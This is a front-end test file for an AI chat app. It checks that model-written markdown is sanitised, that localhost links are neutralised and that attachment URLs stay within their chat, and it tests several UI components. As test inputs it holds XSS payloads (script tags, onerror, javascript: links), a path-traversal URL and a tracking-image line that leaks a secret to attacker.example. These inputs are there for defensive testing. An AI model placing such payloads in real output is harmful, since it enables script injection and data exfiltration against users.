import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { MessageResponse } from '@/components/ai-elements/message';
import { Reasoning, ReasoningContent, ReasoningTrigger } from '@/components/ai-elements/reasoning';
import { CrashFallback, ErrorBoundary } from '@/components/error-boundary';
import { isOwnAttachment } from './MessageList';
import { QuestionCard } from './QuestionCard';
import { type ToolPart, toolCallState } from './ToolCall';

const CHAT = 'c0ffee00-0000-4000-8000-000000000001';

describe('markdown from the model', () => {
  const render = (markdown: string): string => renderToStaticMarkup(<MessageResponse>{markdown}</MessageResponse>);

  it('renders ordinary markdown', () => {
    const html = render('# Title\n\nSome **bold** text and `code`.');
    expect(html).toContain('Title');
    expect(html).toContain('bold');
  });

  it('never emits script tags, event handlers or javascript: links', () => {
    const html = render(
      [
        '<script>alert("x")</script>',
        '<img src="x" onerror="alert(1)">',
        '<iframe src="https://example.com"></iframe>',
        '<a href="javascript:alert(1)">raw link</a>',
        '[markdown link](javascript:alert(2))',
        '<div onclick="alert(3)" style="position:fixed">overlay</div>',
        '![tracking pixel](https://attacker.example/pixel.png?leak=secret)',
        '<img src="https://attacker.example/raw.png">',
        '![inline](data:image/png;base64,AAAA)',
      ].join('\n\n'),
    );
    expect(html).not.toMatch(/<script/i);
    expect(html).not.toMatch(/<iframe/i);
    expect(html).not.toMatch(/onerror\s*=/i);
    expect(html).not.toMatch(/onclick\s*=/i);
    expect(html).not.toMatch(/href\s*=\s*"javascript:/i);
    expect(html).not.toMatch(/style\s*=/i);
    // No image is ever loaded from model output: it could carry data out in its URL.
    expect(html).not.toMatch(/<img/i);
    expect(html).not.toContain('attacker.example');
    // The harmless text around the dangerous markup is still shown.
    expect(html).toContain('overlay');
    expect(html).toContain('markdown link');
  });
});

describe('links to this computer in model output', () => {
  const render = (markdown: string): string => renderToStaticMarkup(<MessageResponse>{markdown}</MessageResponse>);

  it('are shown as text, because the session cookie would follow them to a sandbox preview port', () => {
    const html = render(
      ['[open](http://localhost:40827/api/x)', '[b](http://LOCALHOST:1/api)', '[c](http://127.0.0.1:40827/)', '[d](http://2130706433/)', '[e](http://[::1]:9/)', '<a href="http://localhost:5/api">raw</a>'].join('\n\n'),
    );
    // Streamdown renders a link as a button carrying the address; none is left for these.
    expect(html).not.toMatch(/<a\b|data-href|href=/i);
    expect(html).toContain('open');
  });

  it('leaves ordinary links alone', () => {
    expect(render('[docs](https://example.com/localhost)')).toContain('data-href="https://example.com/localhost"');
  });
});

describe('isOwnAttachment', () => {
  it('accepts only attachment URLs of the same chat', () => {
    expect(isOwnAttachment({ url: `/api/chats/${CHAT}/attachments/0f0f0f0f-0000-4000-8000-00000000000a` }, CHAT)).toBe(true);
    for (const url of [
      'https://example.com/a.png',
      'data:image/png;base64,AAAA',
      'javascript:alert(1)',
      `/api/chats/other/attachments/0f0f0f0f-0000-4000-8000-00000000000a`,
      `/api/chats/${CHAT}/attachments/../../../session`,
      `/api/chats/${CHAT}/attachments/`,
    ]) {
      expect(isOwnAttachment({ url }, CHAT)).toBe(false);
    }
  });
});

describe('reasoning', () => {
  const render = (isStreaming: boolean): string =>
    renderToStaticMarkup(
      <Reasoning isStreaming={isStreaming}>
        <ReasoningTrigger />
        <ReasoningContent>because</ReasoningContent>
      </Reasoning>,
    );

  it('is collapsed for a finished turn and open while it streams', () => {
    expect(render(false)).toContain('aria-expanded="false"');
    expect(render(true)).toContain('aria-expanded="true"');
  });
});

describe('question form', () => {
  const part = (toolCallId: string): ToolPart => ({
    type: 'dynamic-tool',
    toolName: 'askUserQuestions',
    toolCallId,
    state: 'input-available',
    input: {
      questions: [
        { id: 'q', question: 'First?', options: [{ id: 'yes', label: 'Yes' }, { id: 'no', label: 'No' }] },
        { id: 'r', question: 'Second?', options: [{ id: 'yes', label: 'Yes' }, { id: 'no', label: 'No' }] },
      ],
    },
  });
  const html = renderToStaticMarkup(
    <>
      <QuestionCard mode="open" onAnswer={() => Promise.resolve()} part={part('call-1')} />
      <QuestionCard mode="open" onAnswer={() => Promise.resolve()} part={part('call-2')} />
    </>,
  );
  const values = (attribute: string): string[] => [...html.matchAll(new RegExp(` ${attribute}="([^"]*)"`, 'g'))].map((match) => match[1] ?? '');

  it('gives every option its own id, with its label pointing at it', () => {
    const ids = values('id');
    expect(ids).toHaveLength(8);
    expect(new Set(ids).size).toBe(8);
    expect(values('for')).toEqual(ids);
  });

  it('keeps each question in its own radio group, across questions and across cards', () => {
    const names = values('name');
    expect(names).toHaveLength(8);
    expect(new Set(names).size).toBe(4);
  });
});

describe('crash fallback', () => {
  it('is an alert with a reload button', () => {
    const html = renderToStaticMarkup(<CrashFallback region="The conversation" />);
    expect(html).toContain('role="alert"');
    expect(html).toContain('The conversation could not be shown');
    expect(html).toMatch(/<button[^>]*>.*Reload<\/button>/);
  });

  it('switches to the fallback without keeping the error', () => {
    expect(ErrorBoundary.getDerivedStateFromError()).toEqual({ crashed: true });
  });
});

describe('toolCallState', () => {
  it('only calls a tool "running" while its turn is', () => {
    expect(toolCallState({ state: 'input-available' }, true)).toBe('running');
    expect(toolCallState({ state: 'input-available' }, false)).toBe('unfinished');
    expect(toolCallState({ state: 'output-available' }, false)).toBe('done');
    expect(toolCallState({ state: 'output-error' }, true)).toBe('failed');
  });
});
